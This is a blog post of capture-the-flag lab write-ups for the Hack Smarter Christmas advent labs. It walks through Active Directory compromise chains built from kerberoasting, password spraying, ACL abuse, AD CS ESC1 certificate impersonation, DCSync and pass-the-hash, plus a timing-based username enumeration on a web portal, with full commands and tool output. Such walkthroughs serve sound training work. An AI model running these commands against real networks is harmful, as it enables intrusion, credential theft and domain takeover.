---
title: Hack Smarter Christmas
date: 2026-12-07 12:00:00 +0100
categories: [Machines]
tags: [Active Directory, Hack Smarter]
math: true
mermaid: true
media_subpath: /assets/posts/2026-12-07-Hack-Smarter-Christmas
image:
  path: banner.png
---

## Hack Smarter Christmas

[Hack Smarter](https://hacksmarter.org) is running a Christmas advent calendar, 25 labs, one unwrapped each day from December 1st to the 25th. Real-world style boxes, free to claim, all skill levels.

I'll be keeping every day's writeup in this single post, so check back as the calendar fills up.

- **Day 1** - MartiniAD
- **Day 2** - Arasaka
- **Day 4** - Hunter (in progress)

---

## Day 1 - MartiniAD

> **Objective:** An adult beverage company "Martini Bars" recently had a corporate breach and the compliance and risk team dictates they perform a penetration test at one of their branch offices. The Hack Smarter team has been authorized to perform an internal black box pentest.
>
> **Initial Access:** The client has provided you with VPN access to their internal network, but no credentials.
{: .prompt-info }

MartiniAD is a small single-host Active Directory box built around the `DRY.MARTINI.BARS` domain. The path runs from an anonymous SMB share leak, through a cracked Kerberoast, a bit of password reuse, and finishes with a DCSync for full domain compromise.

### Recon

A quick port scan shows a standard domain controller:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nmap -p- --min-rate 10000 -sV -Pn 10.1.61.39
```

```
PORT      STATE SERVICE            VERSION
53/tcp    open  domain             Simple DNS Plus
88/tcp    open  kerberos-sec       Microsoft Windows Kerberos
135/tcp   open  msrpc              Microsoft Windows RPC
139/tcp   open  netbios-ssn        Microsoft Windows netbios-ssn
389/tcp   open  ldap               Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http         Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap               Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS)
3269/tcp  open  tcpwrapped
3389/tcp  open  ssl/ms-wbt-server
5985/tcp  open  http               Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf             .NET Message Framing
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Kerberos (88), LDAP (389) and DNS (53) together confirm this is a DC. The host is `DC01.DRY.MARTINI.BARS`, running Windows Server 2025 (Build 26100).

### SMB enumeration

`nxc` shows null authentication is allowed, and there's a non-default `notes` share:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u '' -p '' --shares
SMB         10.1.61.39      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\: 
SMB         10.1.61.39      445    DC01             Share           Permissions            Remark
SMB         10.1.61.39      445    DC01             -----           -----------            ------
SMB         10.1.61.39      445    DC01             ADMIN$                                 Remote Admin
SMB         10.1.61.39      445    DC01             C$                                     Default share
SMB         10.1.61.39      445    DC01             IPC$                                   Remote IPC
SMB         10.1.61.39      445    DC01             NETLOGON                               Logon server share 
SMB         10.1.61.39      445    DC01             notes                                  
SMB         10.1.61.39      445    DC01             SYSVOL                                 Logon server share 
```

The null session can list the share but not read it. However, the **Guest** account is enabled with a blank password, which is enough to RID-brute the domain users:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u 'guest' -p '' --rid-brute
SMB         10.1.61.39      445    DC01             1104: DRY\mprice (SidTypeUser)
SMB         10.1.61.39      445    DC01             1105: DRY\athena.t0 (SidTypeUser)
SMB         10.1.61.39      445    DC01             1106: DRY\ATHENA_SVC (SidTypeUser)
```

Three interesting accounts: `mprice`, `athena.t0`, and the service account `ATHENA_SVC`.

### Reading the notes share

The `notes` share is readable as Guest, and it contains a credential leak:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ smbclient.py 'guest'@10.1.61.39 -no-pass
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use notes
# ls
drw-rw-rw-          0  Tue Jan 20 19:11:00 2026 .
drw-rw-rw-          0  Sat Jan 17 17:38:33 2026 ..
-rw-rw-rw-        129  Tue Jan 20 19:11:00 2026 notes.txt
# get notes.txt
```

```
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

The password is literally `*martini*`. It validates over SMB, LDAP and RDP (but not WinRM):

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*'
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
```

### Collecting BloodHound data

The DC enforces LDAP signing, so a plain simple bind is rejected (`rc=8 strongerAuthRequired`). The clean way around it is to collect over Kerberos instead. First grab a TGT and a matching `krb5.conf` with `nxc`:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*' --generate-tgt mprice.ccache
SMB         10.1.61.39      445    DC01             [+] TGT saved to: mprice.ccache
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u mprice -p '*martini*' --generate-krb5-file krb5.conf
SMB         10.1.61.39      445    DC01             [+] krb5 conf saved to: krb5.conf
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ export KRB5CCNAME=mprice.ccache
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ export KRB5_CONFIG=krb5.conf
```

Then run `rusthound-ce` with Kerberos auth against the DC's FQDN:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ rusthound-ce -d dry.martini.bars -u mprice -p '*martini*' -c All -k -f DC01.DRY.MARTINI.BARS
[2026-12-07T15:09:13Z INFO  rusthound_ce::ldap] Connected to DRY.MARTINI.BARS Active Directory!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 7 users parsed!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 63 groups parsed!
[2026-12-07T15:09:46Z INFO  rusthound_ce::json::maker::common] 1 computers parsed!

RustHound-CE Enumeration Completed at 16:09:46 on 12/07/26! Happy Graphing!
```

### Kerberoasting ATHENA_SVC

`ATHENA_SVC` has an SPN (`HTTP/athena.dry.martini.bars`) and is a member of **Remote Management Users**, which makes it a juicy kerberoast target. Using the ticket we already have:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ GetUserSPNs.py -k dry.martini.bars/mprice -no-pass -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation 
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 19:20:32.856622  <never>               

$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$dry.martini.bars/ATHENA_SVC*$008f2c494b924e508f7890466b4e7559$f546fec6ac5dee30863eb1b96b53d54d...
```

The TGS cracks instantly against `rockyou`:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ john -w=/usr/share/Seclists/Passwords/rockyou.txt hash.kirbi
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
1dirtymartini    (?)
1g 0:00:00:51 DONE (2026-12-07 16:15)
Session completed
```

```
ATHENA_SVC:1dirtymartini
```

### Password reuse to athena.t0

With a fresh password in hand, the obvious next move is to spray it across the other domain users. Export the user list, then spray:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc ldap 10.1.61.39 -u mprice -p '*martini*' --users-export users-dc.txt
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ nxc smb 10.1.61.39 -u users-dc.txt -p '1dirtymartini' --continue-on-success
SMB         10.1.61.39      445    DC01             [-] DRY.MARTINI.BARS\Administrator:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.61.39      445    DC01             [-] DRY.MARTINI.BARS\mprice:1dirtymartini STATUS_LOGON_FAILURE 
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.1.61.39      445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini 
```

`athena.t0` reuses the same password, and the `(Pwn3d!)` tells us it's a local admin on the DC. The `.t0` naming is a dead giveaway for a Tier-0 admin account.

### Domain compromise

Admin on the DC means we can DCSync. Pulling the `krbtgt` hash confirms full domain compromise:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/MaritiniAD$ secretsdump.py athena.t0:1dirtymartini@10.1.61.39 -just-dc-user krbtgt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
[*] Cleaning up... 
```

From here the whole domain is ours, either by dumping the full NTDS or by forging a golden ticket with the `krbtgt` hash.

A nice, clean chain to kick off the calendar: anonymous share credential leak to `mprice` to kerberoast `ATHENA_SVC` to password reuse into the Tier-0 `athena.t0` to DCSync. See you on Day 2.

---

## Day 2 - Arasaka

> **Objective and Scope:** You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, `faraday`.
>
> The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.
{: .prompt-info }

Arasaka is a Cyberpunk-flavoured single-DC box on the `hacksmarter.local` domain. We're handed a low-privileged account and work our way through a chain of Kerberoasts and ACL abuses across a string of service accounts, before finishing with an AD CS **ESC1** attack to impersonate a Domain Admin.

Starting credentials:

```
faraday:hacksmarter123
```

### Recon

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ nmap -p- --min-rate 10000 -sV -Pn 10.1.51.251
```

```
PORT     STATE SERVICE           VERSION
53/tcp   open  domain            Simple DNS Plus
88/tcp   open  kerberos-sec      Microsoft Windows Kerberos
135/tcp  open  msrpc             Microsoft Windows RPC
139/tcp  open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
636/tcp  open  ssl/ldap          Microsoft Windows Active Directory LDAP
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
3268/tcp open  ldap              Microsoft Windows Active Directory LDAP
3389/tcp open  ms-wbt-server     Microsoft Terminal Services
5985/tcp open  http              Microsoft HTTPAPI httpd 2.0
```

`DC01.hacksmarter.local` on Windows Server 2022. The LDAPS certificate is issued by `hacksmarter-DC01-CA`, so there's an **Active Directory Certificate Services** instance in the domain, worth keeping in mind, it ends up being the way in.

### Enumeration

Collecting BloodHound data with our starting account:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ rusthound-ce -d hacksmarter.local -u faraday -p hacksmarter123 -c All --zip
[2026-12-07T16:23:41Z INFO  rusthound_ce::ldap] Connected to HACKSMARTER.LOCAL Active Directory!
[2026-12-07T16:24:13Z INFO  rusthound_ce::objects::enterpriseca] Found 12 enabled certificate templates
[2026-12-07T16:24:13Z INFO  rusthound_ce::json::maker::common] 16 users parsed!

RustHound-CE Enumeration Completed at 17:24:13 on 12/07/26! Happy Graphing!
```

`faraday` can read the domain but only has the standard `READ` on `SYSVOL`/`NETLOGON`. Exporting the user list gives us a nice Cyberpunk cast to spray against:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ nxc ldap 10.1.51.251 -u faraday -p hacksmarter123 --users-export users-dc.txt
LDAP        10.1.51.251     389    DC01             Goro            2025-09-21 16:00:31  Loyal to a fault
LDAP        10.1.51.251     389    DC01             alt.svc         2025-09-21 16:07:42  Trapped for eternity
LDAP        10.1.51.251     389    DC01             Yorinobu        2025-09-21 16:12:44
LDAP        10.1.51.251     389    DC01             Soulkiller.svc  2025-09-21 16:30:13  Certificate managment for soulkiller AI
LDAP        10.1.51.251     389    DC01             the_emperor     2025-11-06 18:19:03
```

A spray of the starting password across the list only comes back for `faraday` itself, so no easy reuse here.

### Kerberoasting alt.svc

Hunting for kerberoastable accounts in BloodHound points at `alt.svc`, which carries the SPN `AI/blackwall.hacksmarter.local`:

![alt.svc is kerberoastable](bh-kerberoast-altsvc.png)

Roasting it and cracking the ticket is instant:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ nxc ldap 10.1.51.251 -u faraday -p hacksmarter123 --kerberoasting hash.kirbi
LDAP        10.1.51.251     389    DC01             [*] sAMAccountName: alt.svc ...
LDAP        10.1.51.251     389    DC01             $krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$...

mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ john -w=/usr/share/Seclists/Passwords/rockyou.txt hash.kirbi
babygirl1        (?)
1g 0:00:00:00 DONE (2026-12-07 17:39)
```

```
alt.svc:babygirl1
```

### alt.svc to Yorinobu (GenericAll)

BloodHound shows `alt.svc` has **GenericAll** over `Yorinobu`:

![alt.svc has GenericAll over Yorinobu](bh-altsvc-yorinobu.png)

A targeted kerberoast of `Yorinobu` doesn't crack, so instead we use the GenericAll to just reset the password with `bloodyAD`:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ bloodyAD -d hacksmarter.local -H 10.1.51.251 -u alt.svc -p babygirl1 set password Yorinobu babygirl1
[+] Password changed successfully!
```

### Yorinobu to Soulkiller.svc (GenericWrite)

`Yorinobu` in turn has **GenericWrite** over `Soulkiller.svc`:

![Yorinobu has GenericWrite over Soulkiller.svc](bh-yorinobu-soulkiller.png)

This time the targeted kerberoast does crack:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ nxc ldap 10.1.51.251 -u YORINOBU -p babygirl1 --kerberoasting a.txt --targeted-kerberoast SOULKILLER.svc
LDAP        10.1.51.251     389    DC01             [+] Found 1 enabled users without SPN.
LDAP        10.1.51.251     389    DC01             [*] sAMAccountName: Soulkiller.svc ...
LDAP        10.1.51.251     389    DC01             $krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$...

mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ john -w=/usr/share/Seclists/Passwords/rockyou.txt a.txt
MYpassword123#   (?)
```

```
Soulkiller.svc:MYpassword123#
```

### ADCS ESC1 to Domain Admin

`Soulkiller.svc` ("Certificate managment for soulkiller AI") has **enrollment rights** on a certificate template called `AI_Takeover`:

![Soulkiller.svc can enroll in AI_Takeover](bh-soulkiller-aitakeover.png)

`certipy` confirms the template is vulnerable to **ESC1**, it lets the enrollee supply their own Subject Alternative Name *and* allows client authentication:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ certipy find -u Soulkiller.svc@hacksmarter.local -p 'MYpassword123#' -dc-ip 10.1.51.251 -vulnerable
```

```
Template Name : AI_Takeover
Enabled       : True
Client Authentication  : True
Enrollee Supplies Subject : True
[+] User Enrollable Principals : HACKSMARTER.LOCAL\Soulkiller.svc
[!] Vulnerabilities : ESC1 - Enrollee supplies subject and template allows client authentication.
```

ESC1 means we can request a certificate for *any* identity we like. Supplying `the_emperor`'s UPN and SID (grabbed from enumeration) mints us a certificate as that user:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ certipy req -u 'Soulkiller.svc@hacksmarter.local' -p 'MYpassword123#' -dc-ip 10.1.51.251 -target DC01.hacksmarter.local -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' -upn 'THE_EMPEROR@HACKSMARTER.LOCAL' -sid 'S-1-5-21-3154413470-3340737026-2748725799-1601'
[*] Successfully requested certificate
[*] Got certificate with UPN 'THE_EMPEROR@HACKSMARTER.LOCAL'
[*] Saving certificate and private key to 'the_emperor.pfx'
```

Authenticating with that certificate gives us a TGT and, via UnPAC-the-hash, `the_emperor`'s NT hash:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ certipy auth -pfx the_emperor.pfx -dc-ip 10.1.51.251
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Got TGT
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```

`the_emperor` is a Domain Admin, so a quick pass-the-hash over WinRM lands us on the DC to grab the root flag:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Arasaka$ evil-winrm-py -u the_emperor -H d87640b0d83dc7f90f5f30bd6789b133 -i 10.1.51.251
evil-winrm-py PS C:\Users\the_emperor\Documents> cd \users\administrator\desktop
evil-winrm-py PS C:\users\administrator\desktop> more root.txt
fcf1dd0f08d1068a2f151fd2ec5ecf05
```

Another tidy chain: `faraday` to kerberoast `alt.svc`, GenericAll to reset `Yorinobu`, GenericWrite to roast `Soulkiller.svc`, then AD CS ESC1 to impersonate the Domain Admin `the_emperor`.

> Day 3 is not out yet, so the calendar jumps ahead to Day 4 for now. I will slot Day 3 in once it drops.
{: .prompt-info }

---

## Day 4 - Hunter

> **Objective / Scope:** You are an operator for the Hack Smarter Red Team, currently conducting a black-box assessment on a client's external login portal. As part of the initial reconnaissance phase, our OSINT analysts have compiled a list of potential usernames.
>
> You need to identify which one is a valid username for the web application. A `usernames.txt` file (1.96 kB) is provided with the lab.
{: .prompt-info }

Hunter swaps the Active Directory boxes for a Linux target running a small web portal. The interesting part so far is the password reset: it returns the same generic message for every username, but the backend leaks a valid account through a timing side-channel. This writeup covers the box up to user enumeration, which is as far as I have taken it; I will extend it once I finish the foothold.

### Recon

Two ports open, SSH and a Python web app served by Werkzeug (Flask):

```bash
# Nmap 7.94SVN scan initiated as: nmap -vvv -p 22,80 -4 -A -Pn 10.0.19.51
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Werkzeug/3.1.4 Python/3.10.12
|_http-title: HackSmarter Portal - Login
| http-methods:
|_  Supported Methods: OPTIONS HEAD GET
```

### The portal

Port 80 serves the `HackSmarter.org` sign-in page, with a password reset linked off the login form at `/reset`.

![Reset Password page](hunter-reset.png)

The box also hands us a userlist of 301 names to work with:

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Hunter$ wc -l usernames.txt
301 usernames.txt
```

The goal at this stage is to narrow those 301 down to a real account, so the reset form is the natural thing to poke at - if it behaves differently for a valid user than an invalid one, it becomes an enumeration oracle.

### No obvious oracle

Submitting a username, valid or not, returns the same non-committal response:

```
If an account matches that username, a reset link has been sent to the email on file.
```

That is deliberately vague and gives nothing away on its own. I tried a couple of angles to pull more out of it:

- Fuzzing for additional endpoints
- Host header injection while fuzzing usernames at `/reset`

Neither led anywhere. The next idea was timing: if a username actually exists, the app presumably goes off and sends a reset email, and that extra work should take measurably longer than the fast rejection path for a user that does not exist.

### Timing side-channel

To test that theory I fuzzed the reset endpoint with ffuf, feeding it the captured request and the userlist. The saved request posts `username=FUZZ` to `/reset`:

```
POST /reset HTTP/1.1
Host: 10.0.19.51
Content-Type: application/x-www-form-urlencoded

username=FUZZ
```

```bash
mark@rwx:~/Desktop/Labs/HackSmarter/Hunter$ ffuf -request req.txt -request-proto http -w usernames.txt
```

The response size is identical across the board (`Size: 1984, Words: 468, Lines: 52`), so there is nothing to filter on in the body. The duration is the tell. Most requests cluster in the same band, roughly 280 to 490ms:

```
william       [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 283ms]
robert        [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 484ms]
charles       [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 484ms]
jeffrey       [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 446ms]
edward        [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 479ms]
```

![ffuf timing results](hunter-ffuf.png)

One name sits well outside that band, taking over a second to come back:

```
joey          [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 1122ms]
```

That outlier is the valid account. The extra latency is the mail-sending path firing for a real user while every invalid name short-circuits. A cleaner way to run this is to sort or filter the results by duration rather than eyeballing them, but the spike for `joey` is obvious enough to pick out by hand.

So we have a confirmed user, `joey`, teased out of an endpoint that was built to give nothing away. That is where my notes currently stop; the next move is to turn `joey` into a foothold (the reset flow itself, or SSH), which I will add once I have worked through it. More to come.
